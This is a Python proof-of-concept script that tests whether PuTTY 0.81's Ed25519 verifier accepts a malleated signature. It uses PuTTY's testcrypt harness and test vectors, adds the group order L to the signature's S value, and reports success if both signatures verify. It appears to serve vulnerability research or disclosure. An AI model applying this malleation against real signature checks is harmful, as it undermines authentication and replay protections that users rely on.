#!/usr/bin/env python3
import os
import struct
import sys


def ssh_string(data: bytes) -> bytes:
    return struct.pack(">I", len(data)) + data


def parse_ssh_string(blob: bytes, offset: int) -> tuple[bytes, int]:
    if offset + 4 > len(blob):
        raise ValueError("short SSH string length")
    length = struct.unpack(">I", blob[offset:offset + 4])[0]
    offset += 4
    if offset + length > len(blob):
        raise ValueError("short SSH string data")
    return blob[offset:offset + length], offset + length


def add_group_order_to_s(sig_raw_64: bytes) -> tuple[bytes, int]:
    if len(sig_raw_64) != 64:
        raise ValueError("expected 64-byte raw Ed25519 signature")

    # Ed25519 group order L (little-endian).
    L = bytes([
        0xED, 0xD3, 0xF5, 0x5C, 0x1A, 0x63, 0x12, 0x58,
        0xD6, 0x9C, 0xF7, 0xA2, 0xDE, 0xF9, 0xDE, 0x14,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10,
    ])

    r = sig_raw_64[:32]
    s = bytearray(sig_raw_64[32:])

    carry = 0
    for i in range(32):
        total = s[i] + L[i] + carry
        s[i] = total & 0xFF
        carry = total >> 8

    return r + bytes(s), carry


def main() -> int:
    root_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), "../.."))
    putty_dir = os.path.join(root_dir, "putty-0.81")
    putty_test_dir = os.path.join(putty_dir, "test")

    testcrypt_bin = os.environ.get(
        "PUTTY_TESTCRYPT",
        os.path.join(putty_dir, "build-uppity-test", "testcrypt"),
    )

    if not os.path.exists(testcrypt_bin):
        print(f"missing testcrypt binary: {testcrypt_bin}", file=sys.stderr)
        return 2

    if not os.path.isdir(putty_test_dir):
        print(f"missing putty test dir: {putty_test_dir}", file=sys.stderr)
        return 2

    os.environ["PUTTY_TESTCRYPT"] = testcrypt_bin
    sys.path.insert(0, putty_test_dir)

    from testcrypt import ssh_key_new_priv, ssh_key_sign, ssh_key_verify  # type: ignore

    # Reuse PuTTY's own Ed25519 test vector material.
    priv_seed = bytes.fromhex(
        "c89955e0f7741d905df0730b3dc2b0ce"
        "1a13134e44fef3d40d60c020ef19df77"
    )
    pub = bytes.fromhex(
        "fdb30673402faf1c8033714f3517e47c"
        "c0f91fe70cf3836d6c23636e3fd2287c"
    )
    msg = bytes.fromhex("507c94c8820d2a5793cbf3442b3d71936f35fe3afef316")

    pub_blob = ssh_string(b"ssh-ed25519") + ssh_string(pub)
    priv_blob = ssh_string(priv_seed)

    key = ssh_key_new_priv("ed25519", pub_blob, priv_blob)
    sig_blob = ssh_key_sign(key, msg, 0)

    alg, pos = parse_ssh_string(sig_blob, 0)
    sig_raw, pos = parse_ssh_string(sig_blob, pos)
    if pos != len(sig_blob):
        print("unexpected trailing bytes in signature blob", file=sys.stderr)
        return 2

    mut_sig_raw, carry = add_group_order_to_s(sig_raw)
    if carry != 0:
        print("overflow while computing S+L; choose another vector", file=sys.stderr)
        return 2

    mut_sig_blob = ssh_string(alg) + ssh_string(mut_sig_raw)

    ok_orig = ssh_key_verify(key, sig_blob, msg)
    ok_mall = ssh_key_verify(key, mut_sig_blob, msg)

    print(f"putty verify(orig) = {ok_orig}")
    print(f"putty verify(S+L)  = {ok_mall}")

    if ok_orig and ok_mall:
        print("PoC success: PuTTY accepts Ed25519 malleated signature (S+L).")
        return 0

    print("PoC failed: expected both signatures to verify.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())

